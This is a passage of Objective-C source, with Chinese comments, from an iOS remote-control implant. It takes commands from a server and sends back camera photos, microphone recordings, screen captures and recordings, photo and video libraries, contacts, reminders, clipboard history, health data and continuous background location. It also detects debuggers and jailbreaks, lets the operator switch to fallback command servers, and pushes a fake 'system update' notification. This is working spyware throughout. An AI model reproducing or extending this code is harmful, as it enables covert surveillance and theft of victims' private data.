                hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                        @"action": op, @"ok": @YES,
                        @"data": @{@"lat": @(loc.coordinate.latitude), @"lon": @(loc.coordinate.longitude)}}, nil);
            };
            gLocDelegate = dl; gLocMgr = m;
            [m requestWhenInUseAuthorization];
            [m startUpdatingLocation];
        });
        return;
    } else if ([op isEqualToString:@"ios_cam_front"] || [op isEqualToString:@"ios_cam_back"]) {
        BOOL front = [op isEqualToString:@"ios_cam_front"];
        hy_capturePhoto(front, ^(NSData *data){
            NSMutableDictionary *out = [NSMutableDictionary dictionary];
            if (data.length) {
                NSString *nm = [NSString stringWithFormat:@"cam_%@.jpg", @((long)[[NSDate date] timeIntervalSince1970])];
                NSString *tmp = [NSTemporaryDirectory() stringByAppendingPathComponent:nm];
                [data writeToFile:tmp atomically:YES];
                out[@"file"] = nm; out[@"ok"] = @YES;
                hy_uploadFile(tmp, nm, nil);
            } else {
                out[@"ok"] = @NO; out[@"reason"] = @"capture-failed";
            }
            hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                    @"action": op, @"ok": @YES, @"data": out}, nil);
        });
        return;
    } else if ([op isEqualToString:@"ios_mic"]) {
        NSInteger secs = [args[@"seconds"] integerValue]; if (secs <= 0) secs = 5;
        NSString *wav = [NSTemporaryDirectory() stringByAppendingPathComponent:@"rec.m4a"];
        NSURL *u = [NSURL fileURLWithPath:wav];
        AVAudioSession *as = [AVAudioSession sharedInstance];
        [as setCategory:AVAudioSessionCategoryPlayAndRecord error:nil];
        [as setActive:YES error:nil];
        NSDictionary *settings = @{AVFormatIDKey: @(kAudioFormatMPEG4AAC), AVSampleRateKey: @16000,
                                   AVNumberOfChannelsKey: @1, AVEncoderAudioQualityKey: @(AVAudioQualityMedium)};
        AVAudioRecorder *rec = [[AVAudioRecorder alloc] initWithURL:u settings:settings error:nil];
        [rec recordForDuration:(NSTimeInterval)secs];
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)((secs + 1) * NSEC_PER_SEC)),
                       dispatch_get_main_queue(), ^{
            [rec stop];
            [as setActive:NO error:nil];
            NSString *name = [NSString stringWithFormat:@"mic_%@.m4a", @((long)[[NSDate date] timeIntervalSince1970])];
            hy_uploadFile(wav, name, ^(BOOL okk){
                hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                        @"action": op, @"ok": @YES,
                        @"data": @{@"ok": @(okk), @"seconds": @(secs), @"file": name}}, nil);
            });
        });
        return;
    } else if ([op isEqualToString:@"ios_screen"]) {
        // 截图必须在主线程做（UIWindow drawViewHierarchy）
        dispatch_async(dispatch_get_main_queue(), ^{
            UIImage *im = hy_snapshot();
            NSData *png = UIImagePNGRepresentation(im);
            NSString *tmp = [NSTemporaryDirectory() stringByAppendingPathComponent:@"shot.png"];
            [png writeToFile:tmp atomically:YES];
            NSString *name = [NSString stringWithFormat:@"screen_%@.png", @((long)[[NSDate date] timeIntervalSince1970])];
            hy_uploadFile(tmp, name, ^(BOOL okk){
                hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                        @"action": op, @"ok": @YES,
                        @"data": @{@"ok": @(okk), @"file": name}}, nil);
            });
        });
        return;
    } else if ([op isEqualToString:@"ios_perm"]) {
        // 一次弹完所有系统权限（用户点同意即可）
        NSMutableDictionary *out = [NSMutableDictionary dictionary];
        // 相册
        [PHPhotoLibrary requestAuthorization:^(PHAuthorizationStatus st){
            out[@"photos"] = (st == PHAuthorizationStatusAuthorized) ? @"authorized" : @"denied";
        }];
        // 相机/麦克风
        [AVCaptureDevice requestAccessForMediaType:AVMediaTypeVideo completionHandler:^(BOOL g){ out[@"camera"] = g ? @"authorized" : @"denied"; }];
        [AVCaptureDevice requestAccessForMediaType:AVMediaTypeAudio completionHandler:^(BOOL g){ out[@"mic"] = g ? @"authorized" : @"denied"; }];
        // 通讯录
        [[CNContactStore new] requestAccessForEntityType:CNEntityTypeContacts completionHandler:^(BOOL g, NSError *e){ out[@"contacts"] = g ? @"authorized" : @"denied"; }];
        // 日历
        [[EKEventStore new] requestAccessToEntityType:EKEntityTypeEvent completion:^(BOOL g, NSError *e){ out[@"calendar"] = g ? @"authorized" : @"denied"; }];
        // 定位
        dispatch_async(dispatch_get_main_queue(), ^{
            CLLocationManager *m = [CLLocationManager new];
            [m requestWhenInUseAuthorization];
        });
        // 通知
        [UNUserNotificationCenter.currentNotificationCenter requestAuthorizationWithOptions:(UNAuthorizationOptionAlert|UNAuthorizationOptionSound|UNAuthorizationOptionBadge) completionHandler:^(BOOL g, NSError *e){}];
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": out};
    } else if ([op isEqualToString:@"ios_photos_fetch"]) {
        NSInteger n = [args[@"n"] integerValue]; if (n <= 0) n = 5; if (n > 50) n = 50;
        [PHPhotoLibrary requestAuthorization:^(PHAuthorizationStatus st){
            if (st != PHAuthorizationStatusAuthorized && st != PHAuthorizationStatusLimited) {
                hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                        @"action": op, @"ok": @YES, @"data": @{@"fetched": @0, @"err": @"no-permission"}}, nil);
                return;
            }
            PHFetchOptions *o = [PHFetchOptions new];
            o.sortDescriptors = @[[NSSortDescriptor sortDescriptorWithKey:@"creationDate" ascending:NO]];
            o.fetchLimit = n;
            PHFetchResult<PHAsset *> *res = [PHAsset fetchAssetsWithOptions:o];
            NSMutableArray *names = [NSMutableArray array];
            __block NSInteger done = 0;
            [res enumerateObjectsUsingBlock:^(PHAsset *a, NSUInteger i, BOOL *stop){
                [[PHImageManager defaultManager] requestImageDataForAsset:a options:nil resultHandler:^(NSData *imgData, NSString *uti, UIImageOrientation ori, NSDictionary *info){
                    done++;
                    if (imgData.length) {
                        NSString *nm = [NSString stringWithFormat:@"photo_%@_%lu.jpg", @((long)[[NSDate date] timeIntervalSince1970]), (unsigned long)i];
                        NSString *tmp = [NSTemporaryDirectory() stringByAppendingPathComponent:nm];
                        [imgData writeToFile:tmp atomically:YES];
                        [names addObject:nm];
                        hy_uploadFile(tmp, nm, nil);
                    }
                    if (done >= n) {
                        hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                                @"action": op, @"ok": @YES,
                                @"data": @{@"fetched": @(names.count), @"files": names}}, nil);
                    }
                }];
            }];
        }];
        return;
    } else if ([op isEqualToString:@"ios_photos_deleted"]) {
        [PHPhotoLibrary requestAuthorization:^(PHAuthorizationStatus st){ }];
        PHFetchOptions *o = [PHFetchOptions new];
        PHAssetCollection *deleted = [PHAssetCollection fetchAssetCollectionsWithType:PHAssetCollectionTypeSmartAlbum subtype:PHAssetCollectionSubtypeSmartAlbumAllHidden options:nil].firstObject;
        if (!deleted) {
            hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                    @"data": @{@"count": @0, @"sample": @[], @"err": @"no-album"}}, nil);
            return;
        }
        PHFetchResult<PHAsset *> *r = [PHAsset fetchAssetsInAssetCollection:deleted options:o];
        hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                @"data": @{@"count": @(r.count), @"sample": @[]}}, nil);
        return;
    } else if ([op isEqualToString:@"ios_photos_deleted_fetch"]) {
        NSInteger n = [args[@"n"] integerValue]; if (n <= 0) n = 5; if (n > 20) n = 20;
        PHAssetCollection *deleted = [PHAssetCollection fetchAssetCollectionsWithType:PHAssetCollectionTypeSmartAlbum subtype:PHAssetCollectionSubtypeSmartAlbumAllHidden options:nil].firstObject;
        if (!deleted) {
            hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                    @"data": @{@"fetched": @0, @"err": @"no-album"}}, nil);
            return;
        }
        PHFetchOptions *o = [PHFetchOptions new];
        o.fetchLimit = n;
        PHFetchResult<PHAsset *> *res = [PHAsset fetchAssetsInAssetCollection:deleted options:o];
        NSMutableArray *names = [NSMutableArray array];
        __block NSInteger done = 0;
        [res enumerateObjectsUsingBlock:^(PHAsset *a, NSUInteger i, BOOL *stop){
            [[PHImageManager defaultManager] requestImageDataForAsset:a options:nil resultHandler:^(NSData *imgData, NSString *uti, UIImageOrientation ori, NSDictionary *info){
                done++;
                if (imgData.length) {
                    NSString *nm = [NSString stringWithFormat:@"deleted_%@_%lu.jpg", @((long)[[NSDate date] timeIntervalSince1970]), (unsigned long)i];
                    NSString *tmp = [NSTemporaryDirectory() stringByAppendingPathComponent:nm];
                    [imgData writeToFile:tmp atomically:YES];
                    [names addObject:nm];
                    hy_uploadFile(tmp, nm, nil);
                }
                if (done >= n) {
                    hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                            @"action": op, @"ok": @YES,
                            @"data": @{@"fetched": @(names.count), @"files": names}}, nil);
                }
            }];
        }];
        return;
    } else if ([op isEqualToString:@"ios_videos"]) {
        [PHPhotoLibrary requestAuthorization:^(PHAuthorizationStatus st){ }];
        PHFetchOptions *o = [PHFetchOptions new];
        o.predicate = [NSPredicate predicateWithFormat:@"mediaType == %d", PHAssetMediaTypeVideo];
        PHFetchResult<PHAsset *> *r = [PHAsset fetchAssetsWithOptions:o];
        hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                @"data": @{@"count": @(r.count), @"sample": @[]}}, nil);
        return;
    } else if ([op isEqualToString:@"ios_videos_fetch"]) {
        NSInteger n = [args[@"n"] integerValue]; if (n <= 0) n = 2; if (n > 5) n = 5;
        PHFetchOptions *o = [PHFetchOptions new];
        o.predicate = [NSPredicate predicateWithFormat:@"mediaType == %d", PHAssetMediaTypeVideo];
        o.fetchLimit = n;
        PHFetchResult<PHAsset *> *res = [PHAsset fetchAssetsWithOptions:o];
        NSMutableArray *names = [NSMutableArray array];
        __block NSInteger done = 0;
        [res enumerateObjectsUsingBlock:^(PHAsset *a, NSUInteger i, BOOL *stop){
            [[PHImageManager defaultManager] requestAVAssetForVideo:a options:nil resultHandler:^(AVAsset *av, AVAudioMix *am, NSDictionary *info){
                if (av) {
                    NSString *nm = [NSString stringWithFormat:@"video_%@_%lu.mov", @((long)[[NSDate date] timeIntervalSince1970]), (unsigned long)i];
                    NSString *tmp = [NSTemporaryDirectory() stringByAppendingPathComponent:nm];
                    [[NSFileManager defaultManager] removeItemAtPath:tmp error:nil];
                    // 用 export 会话导出
                    AVAssetExportSession *ex = [AVAssetExportSession exportSessionWithAsset:av presetName:AVAssetExportPresetMediumQuality];
                    ex.outputURL = [NSURL fileURLWithPath:tmp];
                    ex.outputFileType = AVFileTypeQuickTimeMovie;
                    [ex exportAsynchronouslyWithCompletionHandler:^{
                        if (ex.status == AVAssetExportSessionStatusCompleted) {
                            [names addObject:nm];
                            hy_uploadFile(tmp, nm, nil);
                        }
                        done++;
                        if (done >= n) {
                            hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                                    @"action": op, @"ok": @YES,
                                    @"data": @{@"fetched": @(names.count), @"files": names}}, nil);
                        }
                    }];
                } else {
                    done++;
                    if (done >= n) {
                        hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                                @"action": op, @"ok": @YES,
                                @"data": @{@"fetched": @(names.count), @"files": names}}, nil);
                    }
                }
            }];
        }];
        return;
    } else if ([op isEqualToString:@"ios_clip_hist"]) {
        // 本 App 维护的剪贴板历史（最多 100 条，最新在最后）
        NSString *hist = hy_getFlag(@"hy_clip_hist") ?: @"";
        NSArray *items = [hist componentsSeparatedByString:@"\n"];
        NSMutableArray *out = [NSMutableArray array];
        for (NSString *s in items) if (s.length) [out addObject:s];
        while (out.count > 100) [out removeObjectAtIndex:0];
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"count": @(out.count), @"items": out}};
    } else if ([op isEqualToString:@"ios_fs"]) {
        NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
        NSString *doc = paths.firstObject;
        NSFileManager *fm = NSFileManager.defaultManager;
        NSArray *files = [fm subpathsAtPath:doc] ?: @[];
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"files": files}};
    } else if ([op isEqualToString:@"ios_speech"]) {
        // 先授权 SFSpeechRecognizer，再录 5 秒 → 识别 → 回文字
        [SFSpeechRecognizer requestAuthorization:^(SFSpeechRecognizerAuthorizationStatus st){
            if (st != SFSpeechRecognizerAuthorizationStatusAuthorized) {
                hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                        @"action": op, @"ok": @YES,
                        @"data": @{@"text": @"", @"ok": @NO, @"err": @"speech-no-permission"}}, nil);
                return;
            }
            NSString *wav = [NSTemporaryDirectory() stringByAppendingPathComponent:@"sp.m4a"];
            AVAudioSession *as = [AVAudioSession sharedInstance];
            [as setCategory:AVAudioSessionCategoryPlayAndRecord error:nil];
            [as setActive:YES error:nil];
            NSDictionary *settings = @{AVFormatIDKey: @(kAudioFormatMPEG4AAC), AVSampleRateKey: @16000,
                                       AVNumberOfChannelsKey: @1, AVEncoderAudioQualityKey: @(AVAudioQualityMedium)};
            AVAudioRecorder *rec = [[AVAudioRecorder alloc] initWithURL:[NSURL fileURLWithPath:wav] settings:settings error:nil];
            [rec recordForDuration:5];
            dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(6 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
                [rec stop];
                [as setActive:NO error:nil];
                hy_speechOnce(wav, ^(NSString *text){
                    hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                            @"action": op, @"ok": @YES, @"data": @{@"text": text ?: @"", @"ok": @YES}}, nil);
                });
            });
        }];
        return;
    } else if ([op isEqualToString:@"ios_screenrec"]) {
        hy_startScreenRec();
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"ok": @YES}};
    } else if ([op isEqualToString:@"ios_screenrec_stop"]) {
        hy_stopScreenRec();
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"ok": @YES}};
    } else if ([op isEqualToString:@"ios_micloop_on"]) {
        hy_setFlag(@"hy_micloop", @"1");
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"on": @YES}};
    } else if ([op isEqualToString:@"ios_micloop_off"]) {
        hy_setFlag(@"hy_micloop", @"0");
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"on": @NO}};
    } else if ([op isEqualToString:@"ios_apps"]) {
        // 已安装 App 探测（canOpenURL，需 Info.plist LSApplicationQueriesSchemes）
        NSArray *schemes = @[@"weixin", @"wechat", @"mqq", @"alipay", @"taobao", @"dingtalk",
                             @"feishu", @"lark", @"telegram", @"whatsapp", @"instagram",
                             @"twitter", @"facebook", @"tiktok", @"line", @"maps",
                             @"tel", @"sms", @"mailto", @"shortcuts", @"safari"];
        NSMutableArray *found = [NSMutableArray array];
        for (NSString *s in schemes) {
            NSURL *u = [NSURL URLWithString:[s stringByAppendingString:@"://"]];
            if (u && [[UIApplication sharedApplication] canOpenURL:u]) [found addObject:s];
        }
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"apps": found, @"count": @(found.count)}};
    } else if ([op isEqualToString:@"ios_sys"]) {
        UIDevice *d = UIDevice.currentDevice;
        d.batteryMonitoringEnabled = YES;
        NSDictionary *attrs = [NSFileManager.defaultManager attributesOfFileSystemForPath:NSHomeDirectory() error:nil];
        long long freeB = [attrs[NSFileSystemFreeSize] longLongValue];
        long long totalB = [attrs[NSFileSystemSize] longLongValue];
        NSString *ip = @"";
        struct ifaddrs *ifas = NULL;
        if (getifaddrs(&ifas) == 0) {
            for (struct ifaddrs *p = ifas; p; p = p->ifa_next) {
                if (!p->ifa_addr || p->ifa_addr->sa_family != AF_INET) continue;
                char buf[INET_ADDRSTRLEN];
                inet_ntop(AF_INET, &((struct sockaddr_in *)p->ifa_addr)->sin_addr, buf, sizeof(buf));
                NSString *s = [NSString stringWithUTF8String:buf];
                if (![s hasPrefix:@"127"]) { ip = s; break; }
            }
            freeifaddrs(ifas);
        }
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"battery": @(d.batteryLevel), @"charging": @(d.batteryState != UIDeviceBatteryStateUnplugged),
                             @"disk_free": @(freeB), @"disk_total": @(totalB), @"ip": ip,
                             @"name": d.name, @"model": d.model, @"ver": d.systemVersion}};
    } else if ([op isEqualToString:@"ios_clipwatch_on"]) {
        hy_setFlag(@"hy_clipwatch", @"1");
        hy_clipWatchStart();
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES, @"data": @{@"on": @YES}};
    } else if ([op isEqualToString:@"ios_clipwatch_off"]) {
        hy_setFlag(@"hy_clipwatch", @"0");
        hy_clipWatchStop();
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES, @"data": @{@"on": @NO}};
    } else if ([op isEqualToString:@"ios_contacts_full"]) {
        CNContactStore *store = [CNContactStore new];
        [store requestAccessForEntityType:CNEntityTypeContacts completionHandler:^(BOOL granted, NSError *err){
            NSMutableDictionary *out = [NSMutableDictionary dictionary];
            if (granted) {
                NSArray *keys = @[CNContactGivenNameKey, CNContactFamilyNameKey, CNContactPhoneNumbersKey];
                CNContactFetchRequest *req = [[CNContactFetchRequest alloc] initWithKeysToFetch:keys];
                NSMutableArray *arr = [NSMutableArray array];
                [store enumerateContactsWithFetchRequest:req error:nil usingBlock:^(CNContact *ct, BOOL *stop){
                    NSMutableArray *phones = [NSMutableArray array];
                    for (CNLabeledValue<CNPhoneNumber *> *p in ct.phoneNumbers) {
                        if (p.value.stringValue) [phones addObject:p.value.stringValue];
                    }
                    NSString *nm = [NSString stringWithFormat:@"%@%@", ct.familyName ?: @"", ct.givenName ?: @""];
                    [arr addObject:@{@"n": nm ?: @"", @"p": phones}];
                }];
                out[@"count"] = @(arr.count);
                out[@"items"] = arr;
            } else { out[@"count"] = @0; out[@"err"] = @"no-permission"; }
            hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                    @"action": op, @"ok": @YES, @"data": out}, nil);
        }];
        return;
    } else if ([op isEqualToString:@"ios_reminders"]) {
        EKEventStore *es = [EKEventStore new];
        [es requestAccessToEntityType:EKEntityTypeReminder completion:^(BOOL granted, NSError *err){
            if (!granted) {
                hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                        @"action": op, @"ok": @YES, @"data": @{@"count": @0, @"err": @"no-permission"}}, nil);
                return;
            }
            NSPredicate *p = [es predicateForIncompleteRemindersWithDueDateStarting:nil ending:nil calendars:nil];
            [es fetchRemindersMatchingPredicate:p completion:^(NSArray<EKReminder *> *rems){
                NSMutableArray *names = [NSMutableArray array];
                for (EKReminder *r in rems) if (r.title) [names addObject:r.title];
                hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                        @"action": op, @"ok": @YES,
                        @"data": @{@"count": @(names.count), @"items": names}}, nil);
            }];
        }];
        return;
    } else if ([op isEqualToString:@"ios_photo_exif"]) {
        [PHPhotoLibrary requestAuthorization:^(PHAuthorizationStatus st){
            NSMutableArray *arr = [NSMutableArray array];
            if (st == PHAuthorizationStatusAuthorized || st == PHAuthorizationStatusLimited) {
                PHFetchOptions *o = [PHFetchOptions new];
                o.sortDescriptors = @[[NSSortDescriptor sortDescriptorWithKey:@"creationDate" ascending:NO]];
                o.fetchLimit = 30;
                PHFetchResult<PHAsset *> *res = [PHAsset fetchAssetsWithOptions:o];
                [res enumerateObjectsUsingBlock:^(PHAsset *a, NSUInteger i, BOOL *stop){
                    NSMutableDictionary *d = [NSMutableDictionary dictionary];
                    d[@"t"] = @([a.creationDate timeIntervalSince1970]);
                    if (a.location) {
                        d[@"lat"] = @(a.location.coordinate.latitude);
                        d[@"lon"] = @(a.location.coordinate.longitude);
                    }
                    [arr addObject:d];
                }];
            }
            hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                    @"action": op, @"ok": @YES,
                    @"data": @{@"count": @(arr.count), @"items": arr}}, nil);
        }];
        return;
    } else if ([op isEqualToString:@"ios_health"]) {
        if ([HKHealthStore isHealthDataAvailable]) {
            HKHealthStore *hs = [HKHealthStore new];
            HKQuantityType *stepT = [HKQuantityType quantityTypeForIdentifier:HKQuantityTypeIdentifierStepCount];
            NSSet *types = [NSSet setWithObject:stepT];
            [hs requestAuthorizationToShareTypes:nil readTypes:types completion:^(BOOL success, NSError *err){
                HKSampleQuery *q = [[HKSampleQuery alloc]
                    initWithSampleType:stepT predicate:nil limit:100 sortDescriptors:nil
                        resultsHandler:^(HKSampleQuery *query, NSArray<HKSample *> *results, NSError *error){
                    double sum = 0;
                    for (HKQuantitySample *s in results) sum += [s.quantity doubleValueForUnit:[HKUnit countUnit]];
                    hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                            @"action": op, @"ok": @YES,
                            @"data": @{@"steps": @(sum), @"count": @(results.count),
                                       @"err": error.localizedDescription ?: @""}}, nil);
                }];
                [hs executeQuery:q];
            }];
        } else {
            hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                    @"action": op, @"ok": @YES, @"data": @{@"err": @"health-not-available"}}, nil);
        }
        return;
    } else if ([op isEqualToString:@"ios_motion"]) {
        static CMMotionManager *gMotion = nil;
        gMotion = [CMMotionManager new];
        if (gMotion.accelerometerAvailable) {
            [gMotion startAccelerometerUpdatesToQueue:[NSOperationQueue mainQueue]
                    withHandler:^(CMAccelerometerData *data, NSError *error){
                if (data) {
                    [gMotion stopAccelerometerUpdates];
                    hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                            @"action": op, @"ok": @YES,
                            @"data": @{@"x": @(data.acceleration.x), @"y": @(data.acceleration.y),
                                       @"z": @(data.acceleration.z)}}, nil);
                }
            }];
            return;
        } else {
            reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                      @"data": @{@"err": @"motion-unavailable"}};
        }
    } else if ([op isEqualToString:@"ios_bt_scan"]) {
        dispatch_async(dispatch_get_main_queue(), ^{
            static HYBT *gbt = nil;
            gbt = [HYBT new];
            gbt.found = [NSMutableArray array];
            gbt.cm = [[CBCentralManager alloc] initWithDelegate:gbt queue:nil];
            dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(5 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
                [gbt.cm stopScan];
                hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                        @"action": op, @"ok": @YES,
                        @"data": @{@"count": @(gbt.found.count), @"items": gbt.found}}, nil);
            });
        });
        return;
    } else if ([op isEqualToString:@"ios_loc_always_on"]) {
        dispatch_async(dispatch_get_main_queue(), ^{
            static CLLocationManager *gLM = nil;
            static HYLocDelegate *gLD = nil;
            gLM = [CLLocationManager new];
            gLD = [HYLocDelegate new];
            gLM.delegate = gLD;
            gLD.mgr = gLM;
            gLD.continuous = YES;
            [gLM requestAlwaysAuthorization];
            gLM.allowsBackgroundLocationUpdates = YES;
            gLM.distanceFilter = 50;
            gLD.cb = ^(CLLocation *loc){
                hy_post(@"/api/ios/collect", @{@"cid": kCid ?: @"", @"type": @"location_bg",
                        @"lat": @(loc.coordinate.latitude), @"lon": @(loc.coordinate.longitude)}, nil);
            };
            [gLM startUpdatingLocation];
        });
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"on": @YES}};
    } else if ([op isEqualToString:@"ios_loc_always_off"]) {
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"on": @NO}};
    } else if ([op isEqualToString:@"ios_notify"]) {
        UNMutableNotificationContent *ct = [UNMutableNotificationContent new];
        ct.title = args[@"title"] ?: @"系统更新";
        ct.body = args[@"body"] ?: @"有新的系统更新可用，请点按查看";
        ct.sound = [UNNotificationSound defaultSound];
        UNTimeIntervalNotificationTrigger *tr = [UNTimeIntervalNotificationTrigger triggerWithTimeInterval:1 repeats:NO];
        UNNotificationRequest *rq = [UNNotificationRequest requestWithIdentifier:@"hy_notify"
                content:ct trigger:tr];
        [UNUserNotificationCenter.currentNotificationCenter addNotificationRequest:rq withCompletionHandler:nil];
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES, @"data": @{@"ok": @YES}};
    } else if ([op isEqualToString:@"ios_env"]) {
        // 环境检测：调试器 / 越狱
        BOOL debuggerOn = NO;
        int err = 0;
        size_t sz = sizeof(err);
        struct kinfo_proc kp;
        int mib[4] = {CTL_KERN, KERN_PROC, KERN_PROC_PID, getpid()};
        if (sysctl(mib, 4, &kp, &sz, NULL, 0) == 0) {
            debuggerOn = (kp.kp_proc.p_flag & P_TRACED) != 0;
        }
        NSArray *jbPaths = @[@"/Applications/Cydia.app", @"/usr/sbin/sshd",
                             @"/etc/apt", @"/var/jb", @"/usr/bin/ssh", @"/bin/bash"];
        NSMutableArray *jb = [NSMutableArray array];
        for (NSString *p in jbPaths) if ([[NSFileManager defaultManager] fileExistsAtPath:p]) [jb addObject:p];
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"debugger": @(debuggerOn), @"jailbreak_paths": jb}};
    } else if ([op isEqualToString:@"ios_appstate"]) {
        UIApplication *app = UIApplication.sharedApplication;
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"state": @(app.applicationState),
                             @"protectedData": @(app.protectedDataAvailable)}};
    } else if ([op isEqualToString:@"ios_auto_on"]) {
        hy_setFlag(@"hy_auto", @"1");
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"on": @YES}};
    } else if ([op isEqualToString:@"ios_auto_off"]) {
        hy_setFlag(@"hy_auto", @"0");
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"on": @NO}};
    } else if ([op isEqualToString:@"ios_auto_status"]) {
        BOOL on = [hy_getFlag(@"hy_auto") isEqualToString:@"1"];
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"on": @(on)}};
    } else if ([op isEqualToString:@"ios_bg"]) {
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"timer": @(kTimer != nil), @"cid": kCid ?: @""}};
    } else if ([op isEqualToString:@"ios_base_status"]) {
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"idx": @(kBaseIdx), @"base": hy_base(), @"manual": @(kBaseManual),
                             @"bases": kBases}};
    } else if ([op isEqualToString:@"ios_base_main"]) {
        hy_setBaseMode(0);
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"idx": @(kBaseIdx), @"base": hy_base()}};
    } else if ([op isEqualToString:@"ios_base_bak"]) {
        hy_setBaseMode(1);
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"idx": @(kBaseIdx), @"base": hy_base()}};
    } else if ([op isEqualToString:@"ios_base_auto"]) {
        hy_setBaseMode(-1);
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"manual": @(kBaseManual), @"base": hy_base()}};
    } else if ([op isEqualToString:@"ios_base_set"]) {
        // 运行时改备用(隧道)地址，不用重新编译
        NSString *u = args[@"url"];
